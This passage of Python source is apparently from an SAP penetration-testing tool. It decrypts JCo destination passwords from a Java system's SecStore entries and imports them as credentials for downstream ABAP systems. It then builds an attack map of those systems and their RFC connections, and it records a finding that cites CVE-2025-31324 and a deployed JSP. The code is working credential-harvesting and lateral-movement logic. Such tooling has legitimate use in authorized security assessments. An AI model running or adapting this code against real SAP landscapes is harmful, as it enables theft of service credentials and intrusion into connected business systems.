    # Step 3 — passwords are in VBYTES; trigger SecStore decrypt to populate
    # node.java_secstore_entries cache, then index it by (cid, name).
    print(f"[*] {node.sid}: Step 3/3 — decrypt destination passwords via "
          f"SecStore extraction (also caches all 1700+ J2EE_CONFIGENTRY rows)")
    if not (node.java_secstore_entries or []):
        extract_java_secstore(node, state)
    pwd_index = {}
    for row in node.java_secstore_entries or []:
        if row.get("source") != "J2EE_CONFIGENTRY":
            continue
        if row.get("name") == "#~jco.client.passwd":
            pwd_index[row.get("cid")] = row.get("value", "")

    # Apply passwords + plot.
    for d in dests:
        d["password"] = pwd_index.get(d["cid"], "")

    # Persist on the node + plot.
    node.java_destinations = dests
    print(f"[*] {node.sid}: ===== plotting onto map =====")
    for d in dests:
        target_sid = d.get("target_sid", "")
        host       = d.get("ashost", "")
        client     = d.get("client", "") or ""
        user       = d.get("user", "")
        pwd        = d.get("password", "")
        sysnr      = d.get("sysnr", "")

        if not target_sid:
            # Some destinations don't fill r3name — try to derive from
            # destination.name (e.g. "to_S4H" → "S4H") as a hint only.
            m = re.match(r"^to[_-](?P<sid>[A-Z0-9]{3})$", d.get("name", ""),
                          flags=re.IGNORECASE) if d.get("name") else None
            if m:
                target_sid = m.group("sid").upper()
                print(f"[*] {node.sid}:   {d['name']}: SID derived from "
                      f"destination name → {target_sid}")

        # Find or create the target node.
        if target_sid:
            target_node = state.get_node(target_sid)
        else:
            target_node = None
        if target_node is None and target_sid:
            instances = []
            if sysnr:
                instances.append(InstanceInfo(
                    instance_nr=sysnr.zfill(2), ip=host or "",
                    ports={int("33" + sysnr.zfill(2)): "gateway"}))
            target_node = SAPNode(
                sid=target_sid, system_type="ABAP",
                hostname=host, ip=host or "",
                instances=instances,
                saprouter=node.saprouter)
            state.add_node(target_node)
            result["added_nodes"] += 1
            print(f"[+] {node.sid}:   plotted new ABAP node {target_sid} "
                  f"@ {host}:{sysnr}")

        # Credentials on the target.
        if target_node and user and pwd:
            already = any(c.username == user and c.password == pwd
                            and c.client == (client or "")
                            for c in target_node.credentials)
            if not already:
                target_node.credentials.append(Credentials(
                    username=user, password=pwd,
                    client=client or "000",
                    instance_nr=sysnr.zfill(2) if sysnr else "00",
                    verified=False,
                ))
                result["credentials_added"] += 1
                print(f"[+] {node.sid}:   imported {user}@{target_sid} "
                      f"client {client} credential")

        # RFC edge from this Java node → target.
        if target_node:
            edge_dest = d.get("name") or f"jco_{d.get('cid','?')}"
            existing = [c for c in state.connections
                         if c.source_sid == node.sid
                            and c.target_sid == target_sid
                            and c.destination_name == edge_dest]
            if not existing:
                state.add_connection(RFCConnection(
                    source_sid=node.sid,
                    source_host=node.hostname or node.ip,
                    target_sid=target_sid,
                    target_host=host,
                    target_ip=host if host.count(".") == 3 else "",
                    target_instance_nr=sysnr.zfill(2) if sysnr else "",
                    destination_name=edge_dest,
                    rfc_user=user or "",
                    client=client or "",
                    secstore_password=pwd or "",
                    tested=False, logon_tested=False,
                ))
                result["added_edges"] += 1
                print(f"[+] {node.sid}:   added RFC edge "
                      f"{node.sid} → {target_sid} (dest={edge_dest}, "
                      f"user={user or '<empty>'})")

    # Finding on the source node summarizing the dump.
    if dests:
        targets_seen = sorted(set(d.get("target_sid", "")
                                    for d in dests if d.get("target_sid")))
        f = Finding(
            name="JCo destinations enumerated",
            severity=Severity.HIGH,
            description=(
                f"{len(dests)} JCo destination(s) read from "
                f"J2EE_CONFIGENTRY.  Downstream targets: "
                f"{', '.join(targets_seen) if targets_seen else '(none parsed)'}."
            ),
            remediation=(
                "Restrict OS-level access to /usr/sap/<SID>/SYS/global/"
                "security/data/SecStore.{properties,key}.  Patch the "
                "vulnerability used to deploy the JSP "
                "(CVE-2025-31324 or RFC Gateway exposure).  Audit the "
                "credentials in each destination and rotate any that are "
                "shared or over-privileged."
            ),
            detail=", ".join(d["name"] for d in dests[:30]) +
                    ("..." if len(dests) > 30 else ""),
        )
        if not any(x.name == f.name for x in node.findings):
            node.findings.append(f)

    print(f"[+] {node.sid}: ===== summary =====")
    print(f"[+] {node.sid}:   destinations parsed: {len(dests)}")
    print(f"[+] {node.sid}:   downstream nodes plotted: {result['added_nodes']}")
    print(f"[+] {node.sid}:   credentials imported: {result['credentials_added']}")
    print(f"[+] {node.sid}:   RFC edges drawn: {result['added_edges']}")
    result["success"] = True
    result["destinations"] = dests
    return result


# Module-level cache so multi-destination runs that all point at the
# same orphan host only probe it once per extraction.
_sid_probe_cache: dict = {}
